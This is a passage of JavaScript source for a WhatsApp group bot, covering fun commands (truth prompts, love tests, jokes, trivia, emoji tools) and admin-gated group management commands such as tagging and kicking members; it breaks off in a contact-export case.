      "Who's your secret crush?",
      "What's the biggest mistake you've ever made?",
      "Have you ever cheated on a test?",
      "What's the most embarrassing thing that's ever happened to you?",
      "Do you have a hidden talent?",
      "What's the biggest lie you've ever told?",
      "Have you ever been in love?",
      "What's the most spontaneous thing you've ever done?",
      "Who's the person you trust most?",
      "What's the biggest risk you've ever taken?",
      "Have you ever regretted something?",
      "What's the most memorable gift you've received?",
      "Have you ever had a crush on someone older?",
      "What's the biggest lesson you've learned?",
      "Have you ever broken someone's heart?",
      "What's the most exciting thing you've done?",
      "Do you believe in soulmates?",
      "What's the biggest challenge you've faced?",
      "Have you ever kept a secret from your parents?",
      "What's the most creative thing you've done?",
      "Have you ever felt betrayed?",
      "What's the biggest adventure you've been on?",
      "Have you ever had a rival?",
      "What's the most thoughtful thing someone's done for you?",
      "Have you ever forgiven someone?",
      "What's the biggest obstacle you've overcome?",
      "Do you believe in karma?",
      "What's the most romantic thing someone's done for you?",
      "Have you ever taken a risk for love?",
      "What's the biggest surprise you've ever received?",
      "Have you ever had a paranormal experience?",
      "What's the most inspiring story you've heard?",
      "Have you ever helped someone in need?",
      "What's the biggest accomplishment you're proud of?",
    ];

    const truthMessage = truths[Math.floor(Math.random() * truths.length)];
    const buffer = await getBuffer('https://i.ibb.co/305yt26/bf84f20635dedd5dde31e7e5b6983ae9.jpg');

    await conn.sendMessage(
      from,
      {
        image: buffer,
        caption: `*TRUTH*\n${truthMessage}`,
      },
      { quoted: m }
     );
        
}
break
case 'guesscartoon':
case 'cartoonquiz':
case 'guesscharacter':
    try {
        await m.reply("🎮 Fetching a cartoon character...");
        
        const response = await fetch(`${global.mess.siputzx}/api/games/tebakkartun`);
        const data = await response.json();
        
        if (!data.status || !data.data) {
            return m.reply("*Failed to fetch cartoon character.*");
        }
        
        await conn.sendMessage(m.chat, {
            image: { url: data.data.img },
            caption: `🎪 *GUESS THE CARTOON CHARACTER!*\n\nCan you name this character?\n\nReply with your answer!`
        }, { quoted: m });
        
    } catch (error) {
        console.error('Game error:', error);
        m.reply("❌ Error fetching cartoon game.");
    }
  
break
case "compatibility":
case "comp": {
    try {
        // Check if two users are mentioned
        if (!m.mentionedJid || m.mentionedJid.length < 2) {
            return reply("Please mention two users to calculate compatibility.\nUsage: `.compatibility @user1 @user2`");
        }

        const [user1, user2] = m.mentionedJid.slice(0, 2);
        
        // Calculate random compatibility score (1-1000)
        let compatibilityScore = Math.floor(Math.random() * 1000) + 1;

        // Special case for bot owner (replace '256742932677' with your actual owner number)
        const ownerNumber = "256742932677@s.whatsapp.net";
        if (user1 === ownerNumber || user2 === ownerNumber) {
            compatibilityScore = 1000;
        }

        // Format the response
        const resultMessage = 
            `💖 *Compatibility Result* 💖\n\n` +
            `@${user1.split('@')[0]} ❤️ @${user2.split('@')[0]}\n` +
            `Score: ${compatibilityScore}/1000\n\n` +
            `${getCompatibilityMessage(compatibilityScore)}`;

        // Send the result
        await conn.sendMessage(
            m.chat,
            { 
                text: resultMessage,
                mentions: [user1, user2]
            },
            { quoted: m }
        );

    } catch (error) {
        console.error('Error in compatibility command:', error);
        reply(`❌ Error: ${error.message}`);
    }
    break;
}

// Helper function to get a fun message based on score
function getCompatibilityMessage(score) {
    if (score >= 900) return "Soulmates! 💞 You're perfect for each other!";
    if (score >= 700) return "Great match! 💕 You complement each other well.";
    if (score >= 500) return "Good potential! 💗 With some work, this could be great.";
    if (score >= 300) return "Not bad! 💖 There's some chemistry here.";
    return "Might need some work... 💔 But don't give up!";
}
break
case "compliment": {
let compliments = [
        "You're amazing just the way you are! 💖",
        "You light up every room you walk into! 🌟",
        "Your smile is contagious! 😊",
        "You're a genius in your own way! 🧠",
        "You bring happiness to everyone around you! 🥰",
        "You're like a human sunshine! ☀️",
        "Your kindness makes the world a better place! ❤️",
        "You're unique and irreplaceable! ✨",
        "You're a great listener and a wonderful friend! 🤗",
        "Your positive vibes are truly inspiring! 💫",
        "You're stronger than you think! 💪",
        "Your creativity is beyond amazing! 🎨",
        "You make life more fun and interesting! 🎉",
        "Your energy is uplifting to everyone around you! 🔥",
        "You're a true leader, even if you don’t realize it! 🏆",
        "Your words have the power to make people smile! 😊",
        "You're so talented, and the world needs your skills! 🎭",
        "You're a walking masterpiece of awesomeness! 🎨",
        "You're proof that kindness still exists in the world! 💕",
        "You make even the hardest days feel a little brighter! ☀️"
    ];

    let randomCompliment = compliments[Math.floor(Math.random() * compliments.length)];
    let sender = `@${mek.sender.split("@")[0]}`;
    let mentionedUser = m.mentionedJid[0] || (mek.quoted && mek.quoted.sender);
    let target = mentionedUser ? `@${mentionedUser.split("@")[0]}` : "";

    let message = mentionedUser 
        ? `${sender} complimented ${target}:\n😊 *${randomCompliment}*`
        : `${sender}, you forgot to tag someone! But hey, here's a compliment for you:\n😊 *${randomCompliment}*`;

    await conn.sendMessage(mek.chat, { text: message, mentions: [mek.sender, mentionedUser].filter(Boolean) }, { quoted: mek });
}
break
case "8balls": {
    if (!q) return reply("🎱 *Magic 8-Ball*\n\nAsk a yes/no question!\n\n📝 *Example:* .8ball Will I be rich?");
    
    const responses = [
        "Yes, definitely! 🎯",
        "No way! ❌",
        "Ask again later. ⏳",
        "It is certain. ✅",
        "Very doubtful. 🤔",
        "Without a doubt. 💯",
        "My reply is no. 🚫",
        "Signs point to yes. ✨",
        "Maybe... 😐",
        "Absolutely! 🔥",
        "Better not tell you now. 🤫",
        "Cannot predict now. 🌙",
        "Concentrate and ask again. 🧘",
        "Don't count on it. 📉",
        "Most likely. 📈",
        "Outlook good. 🌟",
        "Outlook not so good. 🌧️",
        "Yes - without a doubt. 🎯"
    ];
    
    const answer = responses[Math.floor(Math.random() * responses.length)];
    const text = `🎱 *Magic 8-Ball*\n\n❓ *Question:* ${q}\n\n💬 *Answer:* ${answer}\n\n🎲 *Roll again with* .8ball ${q}`;
    
    // Send directly without buttons
    await conn.sendMessage(m.chat, {
        text: text
    }, { quoted: m });
    
    await conn.sendMessage(m.chat, {
        react: { text: '🎱', key: m.key }
    });
    
   
}
break
case "lovetest": {
if (args.length < 2) return reply("Tag two users! Example: .lovetest @user1 @user2");

    let user1 = args[0].replace("@", "") + "@s.whatsapp.net";
    let user2 = args[1].replace("@", "") + "@s.whatsapp.net";

    let lovePercent = Math.floor(Math.random() * 100) + 1; // Generates a number between 1-100

    let messages = [
        { range: [90, 100], text: "💖 *A match made in heaven!* True love exists!" },
        { range: [75, 89], text: "😍 *Strong connection!* This love is deep and meaningful." },
        { range: [50, 74], text: "😊 *Good compatibility!* You both can make it work." },
        { range: [30, 49], text: "🤔 *It’s complicated!* Needs effort, but possible!" },
        { range: [10, 29], text: "😅 *Not the best match!* Maybe try being just friends?" },
        { range: [1, 9], text: "💔 *Uh-oh!* This love is as real as a Bollywood breakup!" }
    ];

    let loveMessage = messages.find(msg => lovePercent >= msg.range[0] && lovePercent <= msg.range[1]).text;

    let message = `💘 *Love Compatibility Test* 💘\n\n❤️ *@${user1.split("@")[0]}* + *@${user2.split("@")[0]}* = *${lovePercent}%*\n${loveMessage}`;

    await conn.sendMessage(mek.chat, { text: message, mentions: [user1, user2] }, { quoted: mek });
}
break
case "emoji": {
try {
            // Join the words together in case the user enters multiple words
            let text = args.join(" ");
            
            // Map text to corresponding emoji characters
            let emojiMapping = {
                "a": "🅰️",
                "b": "🅱️",
                "c": "🇨️",
                "d": "🇩️",
                "e": "🇪️",
                "f": "🇫️",
                "g": "🇬️",
                "h": "🇭️",
                "i": "🇮️",
                "j": "🇯️",
                "k": "🇰️",
                "l": "🇱️",
                "m": "🇲️",
                "n": "🇳️",
                "o": "🅾️",
                "p": "🇵️",
                "q": "🇶️",
                "r": "🇷️",
                "s": "🇸️",
                "t": "🇹️",
                "u": "🇺️",
                "v": "🇻️",
                "w": "🇼️",
                "x": "🇽️",
                "y": "🇾️",
                "z": "🇿️",
                "0": "0️⃣",
                "1": "1️⃣",
                "2": "2️⃣",
                "3": "3️⃣",
                "4": "4️⃣",
                "5": "5️⃣",
                "6": "6️⃣",
                "7": "7️⃣",
                "8": "8️⃣",
                "9": "9️⃣",
                " ": "␣", // for space
            };

            // Convert the input text into emoji form
            let emojiText = text.toLowerCase().split("").map(char => emojiMapping[char] || char).join("");

            // If no valid text is provided
            if (!text) {
                return reply("Please provide some text to convert into emojis!");
            }

            await conn.sendMessage(mek.chat, {
                text: emojiText,
            }, { quoted: mek });

        } catch (error) {
            console.log(error);
            reply(`Error: ${error.message}`);
        }
}
break
case "emojimix":
case "mixemoji":
case "emix": {
    if (!text) return reply(`🎨 *EMOJI MIXER*\n\nMix two emojis to create a new one!\n\n*Usage:*\n${prefix}emojimix 🥺 🤔\n${prefix}emix 😂 🥲\n${prefix}emojimix 🔥 💀\n\n*Example:*\n${prefix}emojimix 🥺 🤔`);

    // Extract two emojis from text
    const emojiRegex = /[\p{Emoji}\uFE0F\u20E3]/gu;
    const emojis = text.match(emojiRegex);
    
    if (!emojis || emojis.length < 2) {
        return reply(`❌ *Please provide TWO emojis!*\n\nExample: ${prefix}emojimix 😂 🥲`);
    }

    const emoji1 = emojis[0];
    const emoji2 = emojis[1];

    await reply(`🔍 *Mixing ${emoji1} + ${emoji2}...*`);
    await conn.sendMessage(m.chat, { react: { text: "🎨", key: m.key } });

    try {
        const apiUrl = `https://api.nexray.eu.cc/tools/emojimix?emoji1=${encodeURIComponent(emoji1)}&emoji2=${encodeURIComponent(emoji2)}`;
        const response = await axios.get(apiUrl, {
            responseType: 'arraybuffer',
            timeout: 15000
        });

        // Check if response is an image
        const contentType = response.headers['content-type'];
        if (contentType && contentType.includes('image')) {
            await conn.sendMessage(m.chat, {
                image: Buffer.from(response.data),
                caption: `🎨 *Emoji Mix Result*\n\n${emoji1} + ${emoji2} = ?`
            }, { quoted: m });
            await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });
        } else {
            throw new Error('Invalid response from API');
        }

    } catch (error) {
        console.error('Emojimix error:', error);
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
        reply(`❌ *Failed to mix emojis.*\n\nPlease try different emojis or try again later.`);
    }
    
}
break
case "emojigif":
case "egif":
case "emojitogif": {
    if (!text) return reply(`🎨 *EMOJI TO GIF*\n\nConvert an emoji to an animated GIF!\n\n*Usage:*\n${prefix}emojigif 😂\n${prefix}egif 🥺\n${prefix}emojitogif 🔥\n\n*Example:*\n${prefix}emojigif 🤣`);

    // Extract emoji from text
    const emojiRegex = /[\p{Emoji}\uFE0F\u20E3]/gu;
    const emojis = text.match(emojiRegex);
    
    if (!emojis || emojis.length === 0) {
        return reply(`*Please provide an emoji!*\n\nExample: ${prefix}emojigif 😂`);
    }

    const emoji = emojis[0];

    await reply(`*Converting ${emoji} to GIF...*`);
    await conn.sendMessage(m.chat, { react: { text: "🎨", key: m.key } });

    try {
        const apiUrl = `https://api.nexray.eu.cc/tools/emojigif?emoji=${encodeURIComponent(emoji)}`;
        const response = await axios.get(apiUrl, {
            responseType: 'arraybuffer',
            timeout: 15000
        });

        const contentType = response.headers['content-type'];
        if (contentType && contentType.includes('image/gif')) {
            await conn.sendMessage(m.chat, {
                video: Buffer.from(response.data), // GIF as video
                caption: `> ${global.wm}`,
                gifPlayback: true,
                mimetype: 'video/mp4'
            }, { quoted: m });
            await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });
        } else {
            await conn.sendMessage(m.chat, {
                image: Buffer.from(response.data),
                caption: `> ${global.wm}`
            }, { quoted: m });
            await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });
        }

    } catch (error) {
        console.error('Emoji GIF error:', error);
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
        reply(`❌ *Failed to convert emoji to GIF.*\n\nPlease try a different emoji or try again later.`);
    }
    
}
break
case "removebg":
case "removebackground":
case "rmbg": {
    if (!quoted || !/image/.test(mime)) {
        return reply(`*🖼️ REMOVE BACKGROUND*\n\nReply to an image with this command to remove its background.\n\n*Usage:*\n${prefix}removebg (reply to an image)\n${prefix}rmbg (reply to an image)\n\n*Example:* Reply to an image with .removebg`);
    }

    await reply(`🖼️ *Processing image...*\n\n⏳ Removing background, please wait...`);
    await conn.sendMessage(m.chat, { react: { text: "🎨", key: m.key } });

    try {
        // Upload image to catbox
        const imageUrl = await handleMediaUpload(quoted, conn, mime);
        
        if (!imageUrl || imageUrl.includes('exceeds the limit')) {
            return reply(`*Failed to upload image!*\n\nPlease try again with a smaller image.`);
        }

        const apiUrl = `https://api.nexray.eu.cc/tools/removebg?url=${encodeURIComponent(imageUrl)}`;
        const response = await axios.get(apiUrl, {
            responseType: 'arraybuffer',
            timeout: 30000
        });

        const contentType = response.headers['content-type'];
        
        if (contentType && contentType.includes('image')) {
            await conn.sendMessage(m.chat, {
                image: Buffer.from(response.data),
                caption: `✅ *Background removed successfully!*`
            }, { quoted: m });
            await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });
        } else {
            throw new Error('Invalid response from API');
        }

    } catch (error) {
        console.error('RemoveBG error:', error);
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
        reply(`*Failed to remove background!*\n\nPlease try again with a different image.`);
    }
   
}
break
case 'joke': {
    try {
        const apiUrl = `https://api.princetechn.com/api/fun/jokes?apikey=${global.princetechn || 'prince'}`;
        const { data } = await axios.get(apiUrl, { timeout: 10000 });
        
        if (data && data.success && data.result) {
            const joke = data.result;
            const jokeText = `${joke.setup}\n\n${joke.punchline}`;
            await conn.sendMessage(from, { text: jokeText }, { quoted: m });
        } else {
            await conn.sendMessage(from, { text: "Couldn't fetch a joke. Please try again!" }, { quoted: m });
        }
    } catch (error) {
        console.error('Joke error:', error.message);
        await conn.sendMessage(from, { text: "Error fetching joke. Try again later!" }, { quoted: m });
    }
    
}
break
case "valentines": {
    try {
            const axios = require('axios');
            const apiUrl = `https://api.princetechn.com/api/fun/valentines?apikey=prince`;
            const response = await axios.get(apiUrl);
            
            if (response.data?.success && response.data?.result) {
                reply(response.data.result);
            } else {
                reply('Failed to fetch valentine message.');
            }
        } catch (error) {
            console.error('Valentine error:', error);
            reply('Error fetching valentine message.');
        }
}
break
case "pickupline": {
try {
        // Fetch pickup line from the API
        const res = await fetch('https://api.popcat.xyz/pickuplines');
        
        if (!res.ok) {
            throw new Error(`API request failed with status ${res.status}`);
        }

        const json = await res.json();
        console.log('JSON response:', json);

        // Format the pickup line message
        const pickupLine = `*Here's a pickup line for you:*\n\n"${json.pickupline}"\n\n> *© ᴅʀᴏᴘᴘᴇᴅ ʙʏ ${global.botname}*`;

        // Send the pickup line to the chat
        await conn.sendMessage(from, { text: pickupLine }, { quoted: m });

    } catch (error) {
        console.error("Error in pickupline command:", error);
        reply("Sorry, something went wrong while fetching the pickup line. Please try again later.");
    }
}
break
case "trivia": {
try {
      let res = await fetch("https://opentdb.com/api.php?amount=1");
      let json = await res.json();

      let question = json.results[0].question;
      let answer = json.results[0].correct_answer;

      await conn.sendMessage(m.chat, { text: `Question: ${question}\n\nThink you know the answer? Sending the correct answer after 20 seconds` }, { quoted: m });
      
      setTimeout(async () => {
        await conn.sendMessage(m.chat, { text: `Answer: ${answer}` });
      }, 20000); // 20 seconds
    } catch (error) {
      console.error('Error fetching trivia question:', error);
      reply('An error occurred while fetching the trivia question.');
    }
}
break
case "riddle": {
try {
            await reply("🧩 *Loading riddle...*");
            
            const response = await fetch(`${global.mess.siputzx}/api/games/tekadek`);
            const data = await response.json();
            
            if (!data.status || !data.data) {
                return reply("Failed to fetch riddle. Try again later.");
            }
            
            const { soal, jawaban } = data.data;
            
            let message = `*🧩 TEKA-TEKI / RIDDLE*\n\n`;
            message += `❓ *Question:*\n${soal}\n\n`;
            message += `💡 *Answer:* ||${jawaban}||\n\n`;
            message += `_Reply with .riddle to get another riddle_`;
            
            reply(message);
            
        } catch (error) {
            console.error('Riddle error:', error);
            reply("Error fetching riddle. Try again later.");
        }
}
break
case "advice": {
    try {
       const apiUrl = `https://api.princetechn.com/api/fun/advice?apikey=prince`;
            const response = await axios.get(apiUrl);
            
            if (response.data?.success && response.data?.result) {
                reply(response.data.result);
            } else {
                reply('Failed to fetch advice.');
            }
        } catch (error) {
            console.error('Advice error:', error);
            reply('Error fetching advice.');
        }
}
break
case "motivate": {
try {
    const apiUrl = `https://api.princetechn.com/api/fun/motivation?apikey=prince`;
            const response = await axios.get(apiUrl);
            
            if (response.data?.success && response.data?.result) {
                reply(response.data.result);
            } else {
                reply('Failed to fetch motivation message.');
            }
        } catch (error) {
            console.error('Motivation error:', error);
            reply('Error fetching motivation message.');
        }
}
break
case "character": {
try {
        // Ensure the command is used in a group
        if (!isGroup) {
            return reply("This command can only be used in groups.");
        }

        // Extract the mentioned user
        const mentionedUser = m.message.extendedTextMessage?.contextInfo?.mentionedJid?.[0];
        if (!mentionedUser) {
            return reply("Please mention a user whose character you want to check.");
        }

        // Define character traits
        const userChar = [
            "Sigma",
            "Generous",
            "Grumpy",
            "Overconfident",
            "Obedient",
            "Good",
            "Simp",
            "Kind",
            "Patient",
            "Pervert",
            "Cool",
            "Helpful",
            "Brilliant",
            "Sexy",
            "Single",
            "Hot",
            "Gorgeous",
            "Cute",
        ];

        // Randomly select a character trait
        const userCharacterSelection =
            userChar[Math.floor(Math.random() * userChar.length)];

        // Message to send
        const message = `Character of @${mentionedUser.split("@")[0]} is *${userCharacterSelection}* 🔥⚡`;

        // Send the message with mentions
        await conn.sendMessage(from, {
            text: message,
            mentions: [mentionedUser],
        }, { quoted: m });

    } catch (e) {
        console.error("Error in character command:", e);
        reply("An error occurred while processing the command. Please try again.");
    }
}
//=====[GROUP MENU CMDS]======
break 
case "hidetag": case "h": {
if (!m.isGroup) return reply(mess.group)
if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);

let members = groupMembers.map(a => a.id)
conn.sendMessage(m.chat, {text : q ? q : 'Jexploit Is Always Here', mentions: members}, {quoted:m})
}
break
case 'listactive':
case 'activeusers': {
    if (!m.isGroup) return reply(mess.group);
    
     const activeUsers = await GroupDB.getActiveUsers(from, 15);
        
        if (!activeUsers.length) {
            return reply('*📊 No active users found in this group.*\n\nSend some messages first to track activity!');
        }
        
        let message = `📊 *ACTIVE USERS - ${groupName || 'This Group'}*\n\n`;
        
        activeUsers.forEach((user, index) => {
            const medal = index === 0 ? '🥇' : index === 1 ? '🥈' : index === 2 ? '🥉' : '🔹';
            message += `${medal} ${index + 1}. @${user.jid.split('@')[0]} - *${user.count} messages*\n`;
        });
        
        message += `\n📈 *Total tracked users:* ${activeUsers.length}`;
        
        await conn.sendMessage(m.chat, { 
            text: message, 
            mentions: activeUsers.map(u => u.jid) 
        }, { quoted: m });
}
break
case 'listinactive':
case 'inactiveusers': {
    if (!m.isGroup) return reply(mess.group);
    
    try {
        const metadata = await conn.groupMetadata(from);
        const allParticipants = metadata.participants.map(p => p.id);
        
        const inactiveUsers = await GroupDB.getInactiveUsers(from, allParticipants);
        
        if (!inactiveUsers || inactiveUsers.length === 0) {
            return reply('*✅ No inactive users found!*\n\nAll members have sent at least one message since I joined.');
        }
        
        let message = `⚠️ *INACTIVE USERS - ${groupName}*\n\n`;
        message += `_Users who haven't sent any messages since tracking began:_\n\n`;
        
        // Format the list with mentions
        message += inactiveUsers.map((user, i) => `🔹 ${i + 1}. @${user.split('@')[0]}`).join('\n');
        message += `\n\n📊 *Total inactive:* ${inactiveUsers.length}`;

        await conn.sendMessage(m.chat, { 
            text: message, 
            mentions: inactiveUsers 
        }, { quoted: m });
        
    } catch (error) {
        console.error('Error in listinactive command:', error);
        reply('*Error fetching group data from database!*');
    }
    
}
break
case 'groupactivity':
case 'activity': {
    if (!m.isGroup) return reply(mess.group);
    
    try {
        const metadata = await conn.groupMetadata(from);
        const allParticipants = metadata.participants.map(p => p.id);
        const activeUsers = await GroupDB.getActiveUsers(from, 1000); // Get all active users
        const inactiveUsers = await GroupDB.getInactiveUsers(from, allParticipants);
        
        let message = `📊 *GROUP ACTIVITY - ${groupName || 'This Group'}*\n\n`;
        message += `*Total Members:* ${allParticipants.length}\n`;
        message += `✅ *Active Users:* ${activeUsers.length}\n`;
        message += `*Inactive Users:* ${inactiveUsers.length}\n\n`;
        
        if (activeUsers.length > 0) {
            message += `🏆 *Top 3 Active Users:*\n`;
            activeUsers.slice(0, 3).forEach((user, index) => {
                const medals = ['🥇', '🥈', '🥉'];
                message += `${medals[index]} @${user.jid.split('@')[0]} - *${user.count} messages*\n`;
            });
            message += `\n`;
        }
        
        if (inactiveUsers.length > 0) {
            message += `💤 *Inactive Users (${inactiveUsers.length}):*\n`;
            inactiveUsers.slice(0, 5).forEach((user, index) => {
                message += `${index + 1}. @${user.split('@')[0]}\n`;
            });
            if (inactiveUsers.length > 5) {
                message += `... and ${inactiveUsers.length - 5} more`;
            }
        }

        const mentions = [
            ...activeUsers.slice(0, 3).map(u => u.jid),
            ...inactiveUsers.slice(0, 5)
        ];
        
        await conn.sendMessage(m.chat, { 
            text: message, 
            mentions: mentions 
        }, { quoted: m });
        
    } catch (error) {
        console.error('Error in groupactivity command:', error);
        await reply('❌ *Error fetching group activity!*');
    }
    
}
break
case 'kickinactive':
case 'removeinactive': {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);

    try {
        const metadata = await conn.groupMetadata(from);
        const allParticipants = metadata.participants.map(p => p.id);
        const groupAdmins = metadata.participants.filter(p => p.admin).map(p => p.id);
        
        const inactiveUsers = getInactiveUsers(from, allParticipants)
            .filter(user => !groupAdmins.includes(user)); // Exclude admins

        if (!inactiveUsers.length) {
            return reply('*✅ No inactive users found to kick!*\n\nAll participants have sent messages or are admins.');
        }

        let message = `🚨 *KICKING INACTIVE USERS - ${metadata.subject || 'This Group'}*\n\n`;
        message += `_The following users will be kicked in 25 seconds:_\n\n`;
        message += inactiveUsers.map((user, i) => `🔹 ${i + 1}. @${user.split('@')[0]}`).join('\n');
        message += `\n\n📊 *Total to kick:* ${inactiveUsers.length}`;
        message += `\n⏰ *Time:* 25 seconds`;
        message += `\n❌ *Cancel:* Use *${prefix}cancelkick* to stop`;

        await conn.sendMessage(m.chat, { 
            text: message, 
            mentions: inactiveUsers 
        }, { quoted: m });

        // Store in kick queue
        if (!global.kickQueue) global.kickQueue = new Map();
        global.kickQueue.set(m.chat, { 
            type: 'inactive', 
            users: inactiveUsers,
            timestamp: Date.now()
        });

        // Auto kick after 25 seconds
        setTimeout(async () => {
            if (!global.kickQueue.has(m.chat)) return;
            
            const queueData = global.kickQueue.get(m.chat);
            if (queueData.type === 'inactive') {
                for (let user of inactiveUsers) {
                    try {
                        await conn.groupParticipantsUpdate(m.chat, [user], "remove");
                        // Small delay to avoid rate limiting
                        await new Promise(resolve => setTimeout(resolve, 1000));
                    } catch (userError) {
                        console.error(`Failed to kick ${user}:`, userError);
                    }
                }
                reply('✅ *Inactive users have been kicked successfully!*');
                global.kickQueue.delete(m.chat);
            }
        }, 25000);

    } catch (error) {
        console.error('Error in kickinactive command:', error);
        await reply('❌ *Error processing kick command!*');
    }
    break;
}
case 'cancelkick': {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);

    try {
        if (global.kickQueue && global.kickQueue.has(m.chat)) {
            const queueData = global.kickQueue.get(m.chat);
            const usersCount = queueData.users ? queueData.users.length : 0;
            const kickType = queueData.type === 'inactive' ? 'Inactive Users Kick' : 
                            queueData.type === 'all' ? 'Kick All Members' : 'Unknown Kick';
            
            global.kickQueue.delete(m.chat);
            
            let cancelMessage = `❌ *KICK OPERATION CANCELLED!*\n\n`;
            cancelMessage += `📋 *Type:* ${kickType}\n`;
            cancelMessage += `👥 *Users affected:* ${usersCount}\n`;
            cancelMessage += `⏰ *Cancelled by:* @${m.sender.split('@')[0]}\n`;
            cancelMessage += `✅ *Status:* Successfully cancelled`;
            
            await conn.sendMessage(m.chat, { 
                text: cancelMessage, 
                mentions: [m.sender]
            });
            
        } else {
            reply('❌ *No kick operation in progress!*\n\nThere is no active kick process to cancel.');
        }
    } catch (error) {
        console.error('Error in cancelkick command:', error);
        await reply('❌ *Error cancelling kick operation!*');
    }
    break;
}
case 'kickall':
case 'removeall': {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);

    try {
        const metadata = await conn.groupMetadata(from);
        const allParticipants = metadata.participants.map(p => p.id);
        const groupAdmins = metadata.participants.filter(p => p.admin).map(p => p.id);
        
        // Get all non-admin members (users to kick)
        const usersToKick = allParticipants.filter(user => !groupAdmins.includes(user));

        if (!usersToKick.length) {
            return reply('*✅ No members to kick!*\n\nOnly admins are in this group.');
        }

        let message = `🚨 *KICKING ALL MEMBERS - ${metadata.subject || 'This Group'}*\n\n`;
        message += `_All non-admin members will be removed in 25 seconds:_\n\n`;
        message += usersToKick.map((user, i) => `🔹 ${i + 1}. @${user.split('@')[0]}`).join('\n');
        message += `\n\n📊 *Total to kick:* ${usersToKick.length}`;
        message += `\n*Admins protected:* ${groupAdmins.length}`;
        message += `\n*Time:* 25 seconds`;
        message += `\n*Cancel:* Use *${prefix}cancelkick* to stop`;

        await conn.sendMessage(m.chat, { 
            text: message, 
            mentions: usersToKick 
        }, { quoted: m });

        // Store in kick queue
        if (!global.kickQueue) global.kickQueue = new Map();
        global.kickQueue.set(m.chat, { 
            type: 'all', 
            users: usersToKick,
            timestamp: Date.now()
        });

        // Auto kick after 25 seconds
        setTimeout(async () => {
            if (!global.kickQueue.has(m.chat)) return;
            
            const queueData = global.kickQueue.get(m.chat);
            if (queueData.type === 'all') {
                let successCount = 0;
                let failCount = 0;
                
                for (let user of usersToKick) {
                    try {
                        await conn.groupParticipantsUpdate(m.chat, [user], "remove");
                        successCount++;
                        // Small delay to avoid rate limiting
                        await new Promise(resolve => setTimeout(resolve, 1000));
                    } catch (userError) {
                        console.error(`Failed to kick ${user}:`, userError);
                        failCount++;
                    }
                }
                
                let resultMessage = `✅ *Kick All Operation Completed!*\n\n`;
                resultMessage += `✓ Successfully kicked: ${successCount}\n`;
                if (failCount > 0) {
                    resultMessage += `✗ Failed to kick: ${failCount}\n`;
                }
                resultMessage += `🛡️ Admins remaining: ${groupAdmins.length}`;
                
                reply(resultMessage);
                global.kickQueue.delete(m.chat);
            }
        }, 25000);

    } catch (error) {
        console.error('Error in kickall command:', error);
        await reply('❌ *Error processing kick all command!*');
    }
    break;
}
case "tagall": {
    if (!m.isGroup) return reply(mess.group);
   if (!m.isAdmin) return reply(mess.notadmin);
   if (!m.isBotAdmin) return reply(mess.botadmin);

    let me = m.sender;
    let q = m.text.split(' ').slice(1).join(' ').trim(); // Extract the message after the command
    let teks = `*TAGGED BY:* @${me.split("@")[0]}\n\n*MESSAGE:* ${q || "No message"}\n\n`;
    
    for (let mem of participants) {
        teks += `@${mem.id.split("@")[0]}\n`;
    }
    
    conn.sendMessage(
        m.chat,
        {
            text: teks,
            mentions: participants.map((a) => a.id),
        },
        {
            quoted: m,
        }
    );
}
break
case "togstatus": {
if (!isGroup) return reply(mess.notgroup);
            if (!m.isAdmin) return reply(mess.notadmin);
            if (!m.isBotAdmin) return reply(mess.botadmin);
        
        try {
            const messageText = m.message?.conversation || m.message?.extendedTextMessage?.text || '';
            const quotedMessage = m.message?.extendedTextMessage?.contextInfo?.quotedMessage;
            const commandRegex = /^[.!#/]?(togstatus|swgc|groupstatus|tosgroup)\s*/i;

            if (!quotedMessage && (!messageText.trim() || messageText.trim().match(commandRegex))) {
                return reply(getHelpText());
            }

            let payload = null;
            let textAfterCommand = '';

            if (messageText.trim()) {
                const match = messageText.match(commandRegex);
                if (match) textAfterCommand = messageText.slice(match[0].length).trim();
            }

            if (quotedMessage) {
                payload = await buildPayloadFromQuoted(quotedMessage, conn);
                if (textAfterCommand && payload) {
                    if (payload.video || payload.image || (payload.convertedSticker && payload.image)) {
                        payload.caption = textAfterCommand;
                    }
                }
            } else if (messageText.trim()) {
                if (textAfterCommand) {
                    payload = { text: textAfterCommand };
                } else {
                    return reply(getHelpText());
                }
            }

            if (!payload) {
                return reply(getHelpText());
            }

            // Send group status
            await sendGroupStatus(conn, m.chat, payload);

            const mediaType = detectMediaType(quotedMessage, payload);
            let successMsg = `✅ ${mediaType} sent!`;
            if (payload.caption) successMsg += `\n📝 "${payload.caption}"`;
            if (payload.convertedSticker) successMsg += `\n(sticker → image)`;

            await reply(successMsg);

        } catch (error) {
            console.error('Error in group status command:', error);
            await reply(`Error: ${error.message}`);
        }
}
break
case "mute":
case "close": {
    if (!m.isGroup) return reply(mess.group);
    if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
    
    try {
        await conn.groupSettingUpdate(m.chat, "announcement");
        reply("🔒 *Group closed successfully!*\n\nOnly admins can send messages now.");
    } catch (error) {
        console.error("Error muting group:", error);
        reply("❌ Failed to close the group. Make sure bot has admin permissions.");
    }
}
break;
case "delgrouppp": {
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
        if (!m.isBotAdmin) return reply(mess.botadmin);
        
        await conn.removeProfilePicture(from);
        reply("Group profile picture has been successfully removed.");
}
break
case "setdesc": {
        if (!m.isGroup) return reply(mess.group);
        if (!m.isAdmin) return reply(mess.notadmin);
    if (!m.isBotAdmin) return reply(mess.botadmin);
        
        if (!text) return reply("*Please enter a text*");
        
        await conn.groupUpdateDescription(m.chat, text);
        reply(mess.done);
}
break
case "vcf": {
try {
        if (!isGroup) return reply("This command is for groups only.");
